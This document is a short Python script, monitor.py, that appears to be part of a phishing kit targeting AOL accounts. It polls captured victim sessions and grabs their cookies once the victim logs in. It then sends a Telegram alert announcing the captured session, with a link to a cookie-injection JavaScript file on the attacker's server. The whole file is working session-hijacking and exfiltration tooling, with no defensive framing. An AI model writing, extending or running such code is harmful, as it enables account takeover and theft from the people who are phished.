# monitor.py - Real-time cookie capture
import requests
import json
import time
import os

API_URL = "http://localhost:5000"

def monitor_sessions():
    """Monitor all active sessions"""
    sessions = []
    
    # Check for new sessions
    for file in os.listdir("/tmp/aol_sessions"):
        if file.endswith(".json"):
            with open(f"/tmp/aol_sessions/{file}", 'r') as f:
                session = json.load(f)
                sessions.append(session)
    
    for session in sessions:
        # Check if logged in
        response = requests.get(f"{API_URL}/api/check_login/{session['session_id']}")
        data = response.json()
        
        if data.get('logged_in'):
            print(f"[+] Session {session['session_id']} logged in!")
            
            # Capture cookies
            capture_response = requests.get(f"{API_URL}/capture/{session['session_id']}")
            if capture_response.json().get('success'):
                print(f"[✓] Cookies captured: {len(capture_response.json()['cookies'])}")
                
                # Send to Telegram
                if TELEGRAM_BOT_TOKEN:
                    send_telegram_alert(session['session_id'], capture_response.json())
    
        time.sleep(1)

def send_telegram_alert(session_id, data):
    """Send alert to Telegram"""
    message = f"🎣 AOL Session Captured!\nID: {session_id}\nCookies: {len(data['cookies'])}\nDownload: https://your-vps-domain.com/download/{session_id}_inject.js"
    
    requests.post(
        f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
        json={'chat_id': TELEGRAM_CHAT_ID, 'text': message}
    )

if __name__ == '__main__':
    while True:
        monitor_sessions()
        time.sleep(5)
